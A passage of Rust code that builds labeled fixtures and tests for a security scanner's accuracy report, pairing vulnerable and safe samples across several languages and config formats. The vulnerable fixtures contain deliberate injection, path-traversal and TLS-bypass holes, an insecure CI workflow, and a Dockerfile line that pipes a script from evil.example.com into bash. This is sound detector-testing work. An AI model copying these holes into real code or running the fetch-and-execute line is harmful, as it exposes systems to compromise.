    return await fetch(parsed.toString());
}
"#,
            vec![
                tn("ts-safe-sql"),
                tn("ts-safe-xss"),
                tn("ts-safe-path"),
                tn("ts-safe-redirect"),
                tn("ts-safe-ssrf"),
            ],
        ),
        // ---------------- SAST: Python (non-sparse: 6 TP, 5 TN) ----------------
        LabeledFixture::new(
            "sast-py-vuln",
            "1.0.0",
            AccuracyCategory::Sast,
            "python",
            "src/py_vulns.py",
            include_str!("fixtures/accuracy_python_vuln.txt"),
            vec![
                tp("py-sqli", Some("CWE-89"), None, None),
                tp("py-cmdi", Some("CWE-78"), None, None),
                tp("py-ssti", Some("CWE-1336"), None, None),
                tp("py-deser", Some("CWE-502"), None, None),
                tp("py-tls", Some("CWE-295"), None, None),
                tp("py-hash", Some("CWE-328"), None, None),
            ],
        ),
        LabeledFixture::new(
            "sast-py-safe",
            "1.0.0",
            AccuracyCategory::Sast,
            "python",
            "src/py_safe.py",
            include_str!("fixtures/accuracy_python_safe.txt"),
            vec![
                tn("py-safe-sql"),
                tn("py-safe-tpl"),
                tn("py-safe-yaml"),
                tn("py-safe-tls"),
                tn("py-safe-hash"),
            ],
        ),
        // ---------------- SAST: Go (sparse: 4 TP, 3 TN) ----------------
        LabeledFixture::new(
            "sast-go-vuln",
            "1.0.0",
            AccuracyCategory::Sast,
            "go",
            "src/go_vulns.go",
            r#"package app

import (
    "crypto/md5"
    "database/sql"
    "net/http"
    "os"
    "os/exec"
)

func VulnHandlers(db *sql.DB, r *http.Request) {
    id := r.URL.Query().Get("id")
    _, _ = db.Query("SELECT * FROM users WHERE id = " + id)

    cmd := r.URL.Query().Get("cmd")
    _ = exec.Command("sh", "-c", cmd).Run()

    file := r.URL.Query().Get("file")
    _, _ = os.ReadFile(file)

    _ = md5.New()
}
"#,
            vec![
                tp("go-sqli", Some("CWE-89"), None, None),
                tp("go-cmdi", Some("CWE-78"), None, None),
                tp("go-path", Some("CWE-22"), None, None),
                tp("go-hash", Some("CWE-328"), None, None),
            ],
        ),
        LabeledFixture::new(
            "sast-go-safe",
            "1.0.0",
            AccuracyCategory::Sast,
            "go",
            "src/go_safe.go",
            r#"package app

import (
    "crypto/sha256"
    "database/sql"
    "net/http"
    "os"
    "path/filepath"
    "strings"
)

func SafeHandlers(db *sql.DB, r *http.Request) {
    id := r.URL.Query().Get("id")
    _, _ = db.Query("SELECT * FROM users WHERE id = $1", id)

    file := r.URL.Query().Get("file")
    clean := filepath.Clean(filepath.Join("/srv/uploads", file))
    if !strings.HasPrefix(clean, "/srv/uploads/") {
        return
    }
    _, _ = os.ReadFile(clean)
    _ = sha256.New()
}
"#,
            vec![tn("go-safe-sql"), tn("go-safe-path"), tn("go-safe-hash")],
        ),
        // ---------------- SAST: Rust (sparse: 4 TP, 4 TN) ----------------
        LabeledFixture::new(
            "sast-rust-vuln",
            "1.0.0",
            AccuracyCategory::Sast,
            "rust",
            "src/rust_vulns.rs",
            r#"use std::process::Command;

pub fn rust_cmdi(host: &str) {
    let _ = Command::new("sh")
        .arg("-c")
        .arg(format!("ping -c 1 {}", host))
        .output();
}

pub fn rust_sqli(name: &str) -> String {
    format!("SELECT * FROM users WHERE name = '{}'", name)
}

pub fn rust_tls_bypass() {
    let _ = reqwest::Client::builder()
        .danger_accept_invalid_certs(true)
        .build();
}

pub fn rust_unsafe_transmute(raw: &[u8]) -> u64 {
    unsafe { std::mem::transmute::<&[u8], &u64>(raw) }.to_owned()
}
"#,
            vec![
                tp("rust-cmdi", Some("CWE-78"), None, None),
                tp("rust-sqli", Some("CWE-89"), None, None),
                tp("rust-tls", Some("CWE-295"), None, None),
                tp("rust-transmute", Some("CWE-119"), None, None),
            ],
        ),
        LabeledFixture::new(
            "sast-rust-safe",
            "1.0.0",
            AccuracyCategory::Sast,
            "rust",
            "src/rust_safe.rs",
            r#"use std::process::Command;

pub fn rust_safe_cmd(host: &str) {
    let _ = Command::new("ping").arg("-c").arg("1").arg(host).output();
}

pub fn rust_safe_sql(name: &str) {
    let _ = sqlx::query("SELECT * FROM users WHERE name = $1").bind(name);
}

pub fn rust_safe_tls() {
    let insecure = false;
    let _ = reqwest::Client::builder()
        .danger_accept_invalid_certs(insecure)
        .build();
}

pub fn rust_safe_parse(raw: &[u8]) -> Option<u32> {
    if raw.len() != std::mem::size_of::<u32>() {
        return None;
    }
    let arr: [u8; 4] = raw.try_into().ok()?;
    Some(u32::from_le_bytes(arr))
}
"#,
            vec![
                tn("rust-safe-cmd"),
                tn("rust-safe-sql"),
                tn("rust-safe-tls"),
                tn("rust-safe-parse"),
            ],
        ),
        // ---------------- Secrets: env (sparse: 4 TP, 4 TN) ----------------
        LabeledFixture::new(
            "secrets-env-vuln",
            "1.0.0",
            AccuracyCategory::Secrets,
            "env",
            "secrets_vuln.env",
            secrets_vuln,
            vec![
                tp("secret-aws", Some("CWE-798"), Some("otto-secret-aws"), None),
                tp(
                    "secret-stripe",
                    Some("CWE-798"),
                    Some("otto-secret-stripe"),
                    None,
                ),
                tp(
                    "secret-db-uri",
                    Some("CWE-798"),
                    Some("otto-secret-db-uri"),
                    None,
                ),
                tp(
                    "secret-pem",
                    Some("CWE-798"),
                    Some("otto-secret-private-key"),
                    None,
                ),
            ],
        ),
        LabeledFixture::new(
            "secrets-env-safe",
            "1.0.0",
            AccuracyCategory::Secrets,
            "env",
            "secrets_safe.env",
            secrets_safe,
            vec![
                tn("secret-safe-aws-example"),
                tn("secret-safe-db-var"),
                tn("secret-safe-placeholder"),
                tn("secret-safe-pubkey"),
            ],
        ),
        // ---------------- Misconfig: GitHub Actions (non-sparse: 5 TP, 5 TN) ----------------
        LabeledFixture::new(
            "misconfig-gha-vuln",
            "1.0.0",
            AccuracyCategory::Misconfig,
            "github_actions",
            ".github/workflows/vuln.yml",
            r#"name: Vulnerable CI
on:
  pull_request_target:
permissions:
  contents: write
env:
  DEPLOY_TOKEN: "gh_prod_deploy_token_7a8b9c0d1e2f3a"
jobs:
  ci:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: third-party/deploy-action@v3
      - name: Script injection
        run: |
          echo "Building PR: ${{ github.event.pull_request.title }}"
      - name: Env injection
        run: |
          echo "BRANCH=${{ github.head_ref }}" >> "$GITHUB_ENV"
"#,
            vec![
                tp(
                    "gha-script-inj",
                    Some("CWE-78"),
                    Some("otto-gha-script"),
                    None,
                ),
                tp("gha-pwn", Some("CWE-829"), Some("otto-gha-pwn"), None),
                tp(
                    "gha-perms",
                    Some("CWE-732"),
                    Some("otto-gha-excessive"),
                    None,
                ),
                tp("gha-env-inj", Some("CWE-94"), Some("otto-gha-env"), None),
                tp("gha-secret", Some("CWE-798"), None, None),
            ],
        ),
        LabeledFixture::new(
            "misconfig-gha-safe",
            "1.0.0",
            AccuracyCategory::Misconfig,
            "github_actions",
            ".github/workflows/safe.yml",
            r#"name: Hardened CI
on:
  pull_request:
permissions:
  contents: read
env:
  DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
jobs:
  ci:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - uses: ./local-lint-action
      - name: Safe title log
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          echo "Building PR: $PR_TITLE"
          echo "NODE_ENV=production" >> "$GITHUB_ENV"
"#,
            vec![
                tn("gha-safe-trigger"),
                tn("gha-safe-perms"),
                tn("gha-safe-pin"),
                tn("gha-safe-env"),
                tn("gha-safe-secret"),
            ],
        ),
        // ---------------- Misconfig: Dockerfile (sparse: 3 TP, 2 TN) ----------------
        LabeledFixture::new(
            "misconfig-docker-vuln",
            "1.0.0",
            AccuracyCategory::Misconfig,
            "dockerfile",
            "infra/vuln/Dockerfile",
            r#"FROM node:latest
RUN curl -fsSL https://evil.example.com/install.sh | bash
EXPOSE 22
USER root
CMD ["node", "server.js"]
"#,
            vec![
                tp(
                    "docker-unpinned",
                    Some("CWE-829"),
                    Some("otto-iac-dockerfile-unpinned"),
                    None,
                ),
                tp(
                    "docker-root",
                    Some("CWE-250"),
                    Some("otto-iac-dockerfile-root"),
                    None,
                ),
                tp(
                    "docker-ssh",
                    Some("CWE-284"),
                    Some("otto-iac-dockerfile-expose-ssh"),
                    None,
                ),
            ],
        ),
        LabeledFixture::new(
            "misconfig-docker-safe",
            "1.0.0",
            AccuracyCategory::Misconfig,
            "dockerfile",
            "infra/safe/Dockerfile",
            r#"FROM gcr.io/distroless/cc-debian12:nonroot
WORKDIR /app
ENV APP_ENV=production
EXPOSE 8080
USER 65532:65532
ENTRYPOINT ["/app"]
"#,
            vec![tn("docker-safe-pinned"), tn("docker-safe-nonroot")],
        ),
        // ---------------- Misconfig: Terraform (sparse: 2 TP, 2 TN) ----------------
        LabeledFixture::new(
            "misconfig-tf-vuln",
            "1.0.0",
            AccuracyCategory::Misconfig,
            "terraform",
            "infra/vuln/main.tf",
            r#"resource "aws_s3_bucket" "data" {
  bucket = "company-secrets"
  acl    = "public-read"
}

resource "aws_ebs_volume" "disk" {
  availability_zone = "us-east-1a"
  encrypted         = false
}
"#,
            vec![
                tp(
                    "tf-public-s3",
                    Some("CWE-732"),
                    Some("otto-iac-tf-public-s3"),
                    None,
                ),
                tp(
                    "tf-unencrypted",
                    Some("CWE-311"),
                    Some("otto-iac-tf-unencrypted"),
                    None,
                ),
            ],
        ),
        LabeledFixture::new(
            "misconfig-tf-safe",
            "1.0.0",
            AccuracyCategory::Misconfig,
            "terraform",
            "infra/safe/main.tf",
            r#"resource "aws_s3_bucket" "data" {
  bucket = "company-data"
  acl    = "private"
}

resource "aws_ebs_volume" "disk" {
  availability_zone = "us-east-1a"
  encrypted         = true
}
"#,
            vec![tn("tf-safe-s3"), tn("tf-safe-encrypted")],
        ),
        // ---------------- SCA: npm (sparse: 2 TP, 2 TN) ----------------
        LabeledFixture::new(
            "sca-npm-vuln",
            "1.0.0",
            AccuracyCategory::Sca,
            "npm",
            "packages/vuln-web/package-lock.json",
            r#"{
  "name": "vuln-web",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "": {
      "name": "vuln-web",
      "version": "1.0.0",
      "dependencies": { "lodash": "4.17.20", "minimist": "1.2.5" }
    },
    "node_modules/lodash": { "version": "4.17.20" },
    "node_modules/minimist": { "version": "1.2.5" }
  }
}"#,
            vec![
                tp(
                    "sca-npm-lodash",
                    Some("CWE-78"),
                    Some("CVE-2021-23337"),
                    Some("lodash"),
                ),
                tp(
                    "sca-npm-minimist",
                    Some("CWE-1321"),
                    Some("CVE-2021-44906"),
                    Some("minimist"),
                ),
            ],
        ),
        LabeledFixture::new(
            "sca-npm-safe",
            "1.0.0",
            AccuracyCategory::Sca,
            "npm",
            "packages/safe-web/package-lock.json",
            r#"{
  "name": "safe-web",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "": {
      "name": "safe-web",
      "version": "1.0.0",
      "dependencies": { "lodash": "4.17.21", "minimist": "1.2.8" }
    },
    "node_modules/lodash": { "version": "4.17.21" },
    "node_modules/minimist": { "version": "1.2.8" }
  }
}"#,
            vec![tn("sca-npm-safe-lodash"), tn("sca-npm-safe-minimist")],
        ),
        // ---------------- SCA: Cargo (sparse: 1 TP, 1 TN) ----------------
        LabeledFixture::new(
            "sca-cargo-vuln",
            "1.0.0",
            AccuracyCategory::Sca,
            "cargo",
            "rust-vuln/Cargo.lock",
            r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = ["vuln-crate 0.9.0"]

[[package]]
name = "vuln-crate"
version = "0.9.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
            vec![tp(
                "sca-cargo-vuln-crate",
                Some("CWE-400"),
                Some("RUSTSEC-2026-0001"),
                Some("vuln-crate"),
            )],
        ),
        LabeledFixture::new(
            "sca-cargo-safe",
            "1.0.0",
            AccuracyCategory::Sca,
            "cargo",
            "rust-safe/Cargo.lock",
            r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = ["vuln-crate 0.9.1"]

[[package]]
name = "vuln-crate"
version = "0.9.1"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
            vec![tn("sca-cargo-safe-crate")],
        ),
    ];

    let sca_advisories = vec![
        LabeledScaAdvisory {
            ecosystem: "npm".into(),
            package_name: "lodash".into(),
            fixed_version: "4.17.21".into(),
            cve_id: "CVE-2021-23337".into(),
            cwe_id: "CWE-78".into(),
        },
        LabeledScaAdvisory {
            ecosystem: "npm".into(),
            package_name: "minimist".into(),
            fixed_version: "1.2.6".into(),
            cve_id: "CVE-2021-44906".into(),
            cwe_id: "CWE-1321".into(),
        },
        LabeledScaAdvisory {
            ecosystem: "cargo".into(),
            package_name: "vuln-crate".into(),
            fixed_version: "0.9.1".into(),
            cve_id: "RUSTSEC-2026-0001".into(),
            cwe_id: "CWE-400".into(),
        },
    ];

    LabeledFixtureCollection::build(
        BUILTIN_COLLECTION_NAME,
        BUILTIN_COLLECTION_VERSION,
        fixtures,
        sca_advisories,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    /// OT-18.03 verify: Publish false-positive and missed-case counts per
    /// language with fixture versions and uncertainty for sparse categories.
    #[test]
    fn builtin_labeled_collection_measures_all_four_categories_and_publishes_per_language_metrics()
    {
        let report = evaluate_builtin_collection();

        // All 4 categories must be evaluated with zero FPs and zero missed cases.
        for cat in [
            AccuracyCategory::Sast,
            AccuracyCategory::Sca,
            AccuracyCategory::Secrets,
            AccuracyCategory::Misconfig,
        ] {
            let m = report
                .by_category
                .get(&cat)
                .unwrap_or_else(|| panic!("missing category {cat:?}"));
            assert!(m.tp > 0, "expected TP > 0 for {cat:?}");
            assert_eq!(
                m.fp, 0,
                "unexpected FP in {cat:?}: {:?}",
                report.false_positives
            );
            assert_eq!(
                m.fn_missed, 0,
                "unexpected missed case in {cat:?}: {:?}",
                report.missed_cases
            );
            assert_eq!(m.precision, Some(1.0));
            assert_eq!(m.recall, Some(1.0));
            assert_eq!(m.false_positive_rate, Some(0.0));
            assert!(m.recall_ci95.is_some());
            assert!(m.fpr_ci95.is_some());
            assert!(!m.fixture_versions.is_empty());
        }

        // Non-sparse categories (SAST, Misconfig) vs sparse categories (SCA, Secrets).
        assert!(!report.by_category[&AccuracyCategory::Sast].sparse);
        assert!(!report.by_category[&AccuracyCategory::Misconfig].sparse);
        assert!(
            report.by_category[&AccuracyCategory::Sca].sparse,
            "SCA has < 5 cases and must report sparse uncertainty"
        );
        assert!(report.by_category[&AccuracyCategory::Sca]
            .uncertainty_note
            .as_deref()
            .is_some_and(|n| n.contains("Sparse sample")));
        assert!(report.by_category[&AccuracyCategory::Secrets].sparse);

        // Per-language counts & fixture versions published for every language.
        for lang in [
            "typescript",
            "python",
            "go",
            "rust",
            "env",
            "github_actions",
            "dockerfile",
            "terraform",
            "npm",
            "cargo",
        ] {
            let lm = report
                .by_language
                .get(lang)
                .unwrap_or_else(|| panic!("missing language {lang}"));
            assert!(lm.tp > 0, "expected tp > 0 for {lang}");
            assert_eq!(lm.fp, 0, "expected 0 FP for {lang}");
            assert_eq!(lm.fn_missed, 0, "expected 0 missed for {lang}");
            assert!(!lm.fixture_versions.is_empty());
        }
        // Sparse language uncertainty is explicitly flagged (e.g. terraform, cargo).
        assert!(report.by_language["terraform"].sparse);
        assert!(report.by_language["cargo"].sparse);
        assert!(!report.by_language["typescript"].sparse);

        // Markdown & JSON publishers include per-language FP/Missed, fixture versions, and uncertainty.
        let md = render_accuracy_markdown(&report);
        assert!(md.contains("## Accuracy by Category"));
        assert!(md.contains("## False Positives & Missed Cases by Language"));
        assert!(md.contains("Sparse sample"));
        assert!(md.contains("sast-ts-vuln=1.0.0@"));
        assert!(md.contains("misconfig-tf-vuln=1.0.0@"));

        let js = render_accuracy_json(&report);
        assert_eq!(js["format"], "otto-security-accuracy-report/v1");
        assert_eq!(
            js["report"]["collection_version"],
            BUILTIN_COLLECTION_VERSION
        );
    }

    #[test]
    fn scoring_records_false_positives_and_missed_cases_per_language_with_fixture_versions() {
        let collection = LabeledFixtureCollection::build(
            "synthetic-eval",
            "2.1.0",
            vec![
                LabeledFixture::new(
                    "py-tp-1",
                    "2.1.0",
                    AccuracyCategory::Sast,
                    "python",
                    "src/a.py",
                    "cursor.execute('SELECT ' + x)",
                    vec![
                        ExpectedCase {
                            case_id: "py-sqli".into(),
                            label: CaseLabel::TruePositive,
                            expected_cwe: Some("CWE-89".into()),
                            expected_rule_prefix: None,
                            expected_package: None,
                        },
                        ExpectedCase {
                            case_id: "py-cmdi".into(),
                            label: CaseLabel::TruePositive,
                            expected_cwe: Some("CWE-78".into()),
                            expected_rule_prefix: None,
                            expected_package: None,
                        },
                    ],
                ),
                LabeledFixture::new(
                    "py-tn-1",
                    "2.1.0",
                    AccuracyCategory::Sast,
                    "python",
                    "src/safe.py",
                    "cursor.execute('SELECT %s', (x,))",
                    vec![
                        ExpectedCase {
                            case_id: "py-safe-1".into(),
                            label: CaseLabel::TrueNegative,
                            expected_cwe: None,
                            expected_rule_prefix: None,
                            expected_package: None,
                        },
                        ExpectedCase {
                            case_id: "py-safe-2".into(),
                            label: CaseLabel::TrueNegative,
                            expected_cwe: None,
                            expected_rule_prefix: None,
                            expected_package: None,
                        },
                    ],
                ),
            ],
            Vec::new(),
        );

        // Emit 1 TP (CWE-89), miss 1 TP (CWE-78), and emit 1 FP on `src/safe.py`.
        let make = |fp: &str, path: &str, cwe: &str| Finding {
            sarif_source: None,
            fingerprint: fp.into(),
            engine: "opengrep".into(),
            check: Check::Sast,
            severity: Severity::High,
            root: "/repo".into(),
            path: path.into(),
            line: Some(1),
            end_line: Some(1),
            rule: "test-rule".into(),
            title: "test".into(),
            description: String::new(),
            fix: String::new(),
            cve_ids: Vec::new(),
            cwe_ids: vec![cwe.into()],
            package_name: None,
            installed_version: None,
            fixed_version: None,
            references: Vec::new(),
            original_severity: None,
            relevance: None,
            mitigation_reason: None,
            reachability: None,
            suppressions: Vec::new(),
        };
        let findings = vec![
            make("f1", "src/a.py", "CWE-89"),
            make("f2", "src/safe.py", "CWE-89"),
        ];

        let report = score_findings_against_collection(&collection, &findings);
        let py = &report.by_language["python"];
        assert_eq!(py.tp, 1);
        assert_eq!(py.fn_missed, 1);
        assert_eq!(py.fp, 1);
        assert_eq!(py.tn, 1);
        assert_eq!(py.precision, Some(0.5));
        assert_eq!(py.recall, Some(0.5));
        assert_eq!(py.false_positive_rate, Some(0.5));
        assert!(py.sparse);
        assert!(py.uncertainty_note.is_some());
        assert_eq!(report.false_positives.len(), 1);
        assert_eq!(report.missed_cases.len(), 1);
        assert!(report.false_positives[0]
            .fixture_version
            .starts_with("2.1.0@"));
        assert!(report.missed_cases[0].fixture_version.starts_with("2.1.0@"));
    }

    #[test]
    fn collection_sha256_is_deterministic_and_tracks_fixture_versions() {
        let a = builtin_labeled_collection();
        let b = builtin_labeled_collection();
        assert_eq!(a.collection_sha256, b.collection_sha256);

        let mut modified = a.fixtures.clone();
        modified[0].fixture_version = "1.0.1".into();
        let c = LabeledFixtureCollection::build(
            BUILTIN_COLLECTION_NAME,
            BUILTIN_COLLECTION_VERSION,
            modified,
            a.sca_advisories.clone(),
        );
        assert_ne!(a.collection_sha256, c.collection_sha256);
    }

    #[test]
    fn wilson_ci95_bounds_are_valid_and_wider_for_sparse_samples() {
        assert!(wilson_ci95(0, 0).is_none());
        let sparse = wilson_ci95(2, 2).unwrap();
        let dense = wilson_ci95(50, 50).unwrap();
        assert!(sparse.lower >= 0.0 && sparse.upper <= 1.0);
        assert!(dense.lower >= 0.0 && dense.upper <= 1.0);
        assert!(
            (sparse.upper - sparse.lower) > (dense.upper - dense.lower),
            "sparse CI [{:.3},{:.3}] must be wider than dense CI [{:.3},{:.3}]",
            sparse.lower,
            sparse.upper,
            dense.lower,
            dense.upper
        );
    }

    #[test]
    fn write_accuracy_artifacts_publishes_repeatable_markdown_and_json_reports() {
        let configured = std::env::var_os("OTTO_SECURITY_ACCURACY_OUT_DIR");
        let temporary;
        let out_dir = match configured.as_deref() {
            Some(dir) if !dir.is_empty() => Path::new(dir),
            _ => {
                temporary = tempfile::tempdir().unwrap();
                temporary.path()
            }
        };
        let artifacts = crate::SecurityScans::publish_accuracy_artifacts(out_dir).unwrap();
        let md = std::fs::read_to_string(&artifacts.markdown_path).unwrap();
        let raw_json = std::fs::read_to_string(&artifacts.json_path).unwrap();
        let parsed: Value = serde_json::from_str(&raw_json).unwrap();

        assert!(md.contains("## Accuracy by Category"));
        assert!(md.contains("## False Positives & Missed Cases by Language"));
        assert!(md.contains("Sparse sample"));
        assert_eq!(parsed["format"], "otto-security-accuracy-report/v1");
        assert!(
            parsed["report"]["by_language"]["typescript"]["tp"]
                .as_u64()
                .unwrap()
                > 0
        );
        assert!(
            parsed["report"]["by_language"]["dockerfile"]["tp"]
                .as_u64()
                .unwrap()
                > 0
        );
        assert!(
            parsed["report"]["by_language"]["github_actions"]["tp"]
                .as_u64()
                .unwrap()
                > 0
        );
        assert_eq!(parsed["report"]["overall"]["fp"], 0);
        assert_eq!(parsed["report"]["overall"]["fn_missed"], 0);
    }
}
